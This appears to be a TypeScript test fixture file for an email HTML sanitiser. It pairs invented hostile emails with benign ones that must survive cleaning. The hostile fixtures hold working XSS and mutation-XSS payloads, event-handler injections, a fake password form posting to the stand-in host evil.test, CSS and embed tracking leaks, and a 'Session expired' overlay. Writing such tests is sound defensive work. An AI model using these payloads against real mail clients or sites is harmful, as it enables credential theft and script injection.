// Invented mail. `evil.test` is a URL nothing listed: any request to it is a leak.
export interface Fixture {
  name: string
  html: string
  /** Selectors that must still match after sanitising. */
  keeps?: string[]
  cids?: Record<string, string>
}

/** A 40x40 png. */
export const PIXEL_PNG =
  'iVBORw0KGgoAAAANSUhEUgAAACgAAAAoCAYAAACM/rhtAAAAOklEQVR4nO3OMQEAAAjDMMC/52ECvlRA00nqs3m9AwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAOGsBGgABxfkJNvAAAAAASUVORK5CYII='

const DATA = `data:image/png;base64,${PIXEL_PNG}`

export const FIXTURES: Fixture[] = [
  {
    name: 'script',
    html: `<p>Hello</p><script>top.__pwned=1;fetch('https://evil.test/script')</script><script src="https://evil.test/s.js"></script>`,
  },
  {
    name: 'onerror',
    html: `<img src="https://evil.test/pixel.gif" onerror="top.__pwned=1"><img src=x onerror="top.__pwned=1"><div onclick="top.__pwned=1">Tap</div><svg onload="top.__pwned=1"></svg>`,
  },
  {
    name: 'form',
    html: `<form action="https://evil.test/form" method="post" target="_top"><input name="pw" type="password"><button type="submit">Sign in</button></form><form action="https://evil.test/get"><input type="submit" value="Go"></form>`,
  },
  {
    name: 'meta-refresh',
    html: `<meta http-equiv="refresh" content="0;url=https://evil.test/refresh"><p>Wait</p>`,
  },
  {
    name: 'css-url',
    html: `<style>.a{background-image:url(https://evil.test/bg.png)}@font-face{font-family:x;src:url(https://evil.test/f.woff)}.b{font-family:x}.c{list-style-image:image-set("https://evil.test/set.png" 1x)}</style><div class="a b">A</div><ul class="c"><li>C</li></ul><div style="background:url('https://evil.test/inline.png')">I</div>`,
  },
  {
    name: 'css-import',
    html: `<style>@import "https://evil.test/import.css";@\\69mport url(https://evil.test/escaped.css);.e{background:u\\72l(https://evil.test/escaped.png)}</style><link rel="stylesheet" href="https://evil.test/link.css"><link rel="preload" as="image" href="https://evil.test/preload.png"><p class="e">E</p>`,
  },
  {
    name: 'overlay',
    html: `<div style="position:fixed;inset:0;z-index:99999;background-color:#fff">Session expired</div><p>Under</p>`,
  },
  {
    name: 'embeds',
    html: `<iframe src="https://evil.test/iframe"></iframe><object data="https://evil.test/object"></object><embed src="https://evil.test/embed"><video src="https://evil.test/v.mp4" poster="https://evil.test/poster.png" autoplay></video><audio src="https://evil.test/a.mp3" autoplay></audio><base href="https://evil.test/"><img srcset="https://evil.test/set1.png 1x" alt="s"><picture><source srcset="https://evil.test/source.png"><img alt="p"></picture><table background="https://evil.test/table.png"><tr><td>t</td></tr></table>`,
  },
  {
    name: 'mutation',
    html: `<math><mtext><table><mglyph><style><img src="https://evil.test/mxss.png" onerror="top.__pwned=1"></style></mglyph></table></mtext></math><svg><style><img src=x onerror=top.__pwned=1></style></svg><noscript><p title="</noscript><img src=x onerror=top.__pwned=1>">n</p></noscript><style></style\t><img src="https://evil.test/breakout.png" onerror="top.__pwned=1"><!--><img src=x onerror=top.__pwned=1>-->`,
  },
  {
    name: 'links',
    html: `<p><a id="plain" href="https://evil.test/page">plain</a> <a id="self" href="https://evil.test/self" target="_self">self</a> <a id="top" href="https://evil.test/top" target="_top">top</a> <a id="opener" href="https://evil.test/opener" target="_blank" rel="opener" referrerpolicy="unsafe-url">opener</a> <a id="js" href="javascript:(window.opener||window).top.__pwned=1" target="_blank">js</a> <a id="data" href="data:text/html,<script>fetch('https://evil.test/data')</script>" target="_blank">data</a> <a id="ping" href="#x" ping="https://evil.test/ping">ping</a></p>`,
  },
  {
    name: 'wide-table',
    html: `<table width="1400" border="1" cellpadding="8"><tr><td width="700">left column</td><td width="700">right column</td></tr></table><p>after the table</p>`,
    keeps: ['table[width="1400"]', 'td[width="700"]'],
  },
  {
    name: 'cid-image',
    html: `<p>Signature</p><img src="cid:logo@example" alt="logo" width="200">`,
    cids: { 'logo@example': DATA },
    keeps: ['img[src^="data:image/png"]'],
  },
  {
    name: 'data-image',
    html: `<img src="${DATA}" alt="dot"><p>inline</p>`,
    keeps: ['img[src^="data:image/png"]'],
  },
  {
    name: 'own-dark',
    html: `<html><head><title>Sale</title><style>.hero > h1{color:#f5f5f5} @media (max-width:500px){.hero{padding:4px}}</style></head><body bgcolor="#101014" style="background-image:url(https://evil.test/body.png);position:fixed"><div class="hero" style="padding:16px"><h1>Night sale</h1><font color="#cccccc">Ends Friday</font></div></body></html>`,
    keeps: ['font[color="#cccccc"]', '[style*="background-color"]'],
  },
  {
    name: 'no-colors',
    html: `<p id="text">Hi, lunch on Thursday? The color: of the room does not matter.</p><p><a href="https://example.com/">the place</a></p><blockquote>earlier text</blockquote>`,
    keeps: ['#text', 'a[href="https://example.com/"]', 'blockquote'],
  },
]
